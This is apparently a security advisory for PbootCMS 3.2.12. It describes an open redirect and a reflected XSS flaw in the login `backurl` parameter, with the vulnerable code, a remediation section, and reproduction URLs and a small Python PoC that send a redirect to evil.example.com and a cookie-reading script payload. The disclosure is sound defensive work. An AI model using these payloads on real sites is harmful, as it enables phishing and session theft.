<img width="1916" height="1020" alt="屏幕截图 2026-03-06 194131" src="https://github.com/user-attachments/assets/698afd9f-c2e2-4f33-8429-715ae26857ac" />

# VULN-05: PbootCMS 3.2.12 backurl Open Redirect and Reflected XSS

## Title

PbootCMS 3.2.12 Open Redirect and Reflected XSS via `backurl` Parameter

## Product

PbootCMS

## Affected Version

3.2.12

## Vulnerability Type

- CWE-601: URL Redirection to Untrusted Site
- CWE-79: Cross-Site Scripting

## Severity

- High
- Suggested CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
- Base Score: 6.1

## Overview

The member login flow accepts a `backurl` parameter and uses it directly as a redirect target after successful login. The same value is also inserted into JavaScript output without context-aware encoding, enabling both open redirect and reflected XSS.

## Audit Methodology

The issue was identified through static analysis of the post-login redirect flow and dynamically supported through response inspection using crafted payloads.

## Audit Workflow

1. Reviewed login success redirect handling in `apps/home/controller/MemberController.php`.
2. Traced `backurl` into `alert_location()` in `core/function/helper.php`.
3. Confirmed direct insertion into JavaScript assigned to `location.href`.
4. Built redirect and JavaScript string-breaking payloads.
5. Verified direct reflection of attacker-controlled data in the script context.

## Affected Code Locations

File: `apps/home/controller/MemberController.php`

```php
if (! ! $backurl = get('backurl')) {
    alert_location('登录成功！', $backurl, 1);
}
```

File: `core/function/helper.php`

```php
echo '<script type="text/javascript">alert("' . clear_html_blank($info) . '");location.href="' . $url . '";</script>';
```

## Root Cause

The application trusts a user-controlled redirect target and embeds it into a JavaScript string without output encoding for the correct context.

## Reproduction Steps

Open redirect:

```text
/member/login?backurl=https://evil.example.com/phishing
```

Reflected XSS:

```text
/member/login?backurl=";alert(document.cookie);//
```

## Embedded PoC Script

Source: `security_poc/poc_xss_redirect.py`

```python
import requests
from urllib.parse import urljoin, quote

def test_open_redirect(base_url, session):
    test_url = urljoin(base_url, "/member/login?backurl=https://evil.example.com")
    resp = session.get(test_url, timeout=10)
    print(resp.status_code)
    print(resp.text[:500])

def test_xss_backurl(base_url, session):
    payload = '";alert(document.cookie);//'
    test_url = urljoin(base_url, f"/member/login?backurl={quote(payload)}")
    resp = session.get(test_url, timeout=10)
    print(resp.status_code)
    print(resp.text[:500])

session = requests.Session()
base_url = "http://localhost:8888"
test_open_redirect(base_url, session)
test_xss_backurl(base_url, session)
```

## Impact

- Phishing through post-login redirection to attacker-controlled domains
- Arbitrary JavaScript execution in the victim browser
- Potential session theft and follow-on browser-based attacks

## Remediation

- Restrict redirect targets to relative internal paths or a strict allowlist
- Apply context-aware output encoding for JavaScript sinks
- Prefer server-side redirects over inline script generation
